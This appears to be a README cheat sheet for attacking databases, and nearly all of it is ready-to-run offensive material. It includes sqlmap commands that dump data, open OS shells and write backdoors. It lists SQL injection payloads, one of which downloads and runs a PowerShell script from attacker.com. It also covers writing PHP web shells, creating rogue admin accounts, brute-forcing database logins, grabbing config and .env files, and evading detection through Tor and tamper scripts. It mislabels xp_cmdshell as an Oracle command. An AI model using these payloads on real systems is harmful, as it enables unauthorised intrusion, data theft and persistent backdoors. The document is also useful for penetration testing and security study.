# Database-finding-
# Database Enumeration & Exploitation Cheat Sheet

> ⚠️ For **educational & lab use only**.  
> Do not use these commands on systems without permission.  

---

## 🎯 Database Identification & Recon

```bash
whatweb target.com
curl -I http://target.com | grep -i 'X-Powered-By'
wappalyzer-cli http://target.com
```

---

## 🛠 SQLMap Advanced Usage

```bash
sqlmap -u "http://target.com/index.php?id=1" --dbs
sqlmap -u "http://target.com/index.php?id=1" -D testdb --tables
sqlmap -u "http://target.com/index.php?id=1" -D testdb -T users --columns
sqlmap -u "http://target.com/index.php?id=1" -D testdb -T users --dump
sqlmap -u "http://target.com/index.php?id=1" --passwords
sqlmap -u "http://target.com/index.php?id=1" --os-shell
sqlmap -u "http://target.com/index.php?id=1" --file-read=/etc/passwd
sqlmap -u "http://target.com/index.php?id=1" --file-write=backdoor.php --file-dest=/var/www/html/backdoor.php
sqlmap -u "http://target.com/index.php?id=1" --privileges
sqlmap -u "http://target.com/index.php?id=1" --current-user --current-db
sqlmap -u "http://target.com/index.php?id=1" --users --roles
sqlmap -u "http://target.com/index.php?id=1" --risk=3 --level=5 --tamper=space2comment,between,randomcase
```

---

## 🔐 Manual SQL Injection Payloads

```sql
' OR 1=1--
' UNION SELECT null, @@version--
' AND 1=2 UNION SELECT database(), user()--
' AND SLEEP(5)--
'; EXEC xp_cmdshell('whoami')--

-- Advanced Payloads --
' UNION SELECT 1,2,3,4,5,@@version,@@hostname--
' AND EXISTS(SELECT * FROM users WHERE username='admin' AND LENGTH(password)>10)--
' UNION SELECT null, schema_name FROM information_schema.schemata--
' UNION SELECT null, table_name FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT null, column_name FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT null, LOAD_FILE('/etc/passwd')--
' AND 1=(SELECT COUNT(*) FROM mysql.user WHERE super_priv='Y')--
' ; IF(ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>100,SLEEP(5),0);--
' ; EXEC xp_dirtree 'C:\';--
' ; EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(''http://attacker.com/shell.ps1'')"';--
```

---

## 🧑‍💻 Privilege Escalation & Lateral Movement

```sql
-- MySQL: Check super privileges
SELECT user, super_priv FROM mysql.user WHERE super_priv='Y';

-- Granting privileges (if possible)
GRANT ALL PRIVILEGES ON *.* TO 'hacker'@'%' IDENTIFIED BY 'password' WITH GRANT OPTION;

-- MSSQL: Enable xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

-- MSSQL: Add admin user (if permissions)
EXEC sp_addlogin 'hacker', 'password';
EXEC sp_addsrvrolemember 'hacker', 'sysadmin';

-- PostgreSQL: Write to file
COPY (SELECT '<?php system($_GET["cmd"]); ?>') TO '/var/www/html/shell.php';

-- MongoDB: Create admin user
db.createUser({user: "hacker", pwd: "password", roles: ["root"]})
```

---

## 📂 Directory & Admin Panel Discovery

```bash
gobuster dir -u http://target.com -w wordlist.txt -x php,asp,aspx
wfuzz -u http://target.com/FUZZ -w common_dirs.txt
dirsearch -u http://target.com
ffuf -u http://target.com/FUZZ -w wordlist.txt
```

---

## 📑 File Disclosure & Config Enumeration

```bash
curl -s http://target.com/.env | grep DB_
curl -s http://target.com/backup.sql
curl -s http://target.com/config.php
curl -s http://target.com/database.yml
curl -s http://target.com/wp-config.php
curl -s http://target.com/.git/config
```

---

## 🔓 Brute-Force Attacks

```bash
hydra -L users.txt -P passwords.txt mysql://192.168.1.10
hydra -L users.txt -P passwords.txt postgres://192.168.1.10
hydra -L users.txt -P passwords.txt mssql://192.168.1.10
hydra -L users.txt -P passwords.txt mongodb://192.168.1.10
patator mysql_login host=192.168.1.10 user=FILE0 password=FILE1 0=users.txt 1=passwords.txt
```

---

## ⚡ Post-Exploitation

```sql
SELECT user();
SELECT super_priv FROM mysql.user;
SELECT load_file('/etc/passwd');
SELECT '' INTO OUTFILE '/var/www/html/shell.php';
-- MySQL: Dump all hashes
SELECT user, password FROM mysql.user;
-- MSSQL: Get OS version
SELECT @@version;
-- MSSQL: List all databases
SELECT name FROM master..sysdatabases;
-- PostgreSQL: List roles
SELECT rolname, rolsuper FROM pg_roles;
-- Oracle: Get users
SELECT username FROM all_users;
-- Oracle: Run OS command (if enabled)
EXEC xp_cmdshell 'whoami';
```

---

## 🛡️ Defensive Evasion

```bash
sqlmap --random-agent
sqlmap --tor --tor-type=SOCKS5 --check-tor
sqlmap --tamper=space2comment,between,charunicodeencode
```

---

## 🧩 Misc & Useful Enumeration

```bash
nmap --script=mysql-info,mysql-users,mysql-databases -p3306 192.168.1.10
nmap --script=ms-sql-info -p1433 192.168.1.10
nmap --script=pgsql-brute -p5432 192.168.1.10
```

---
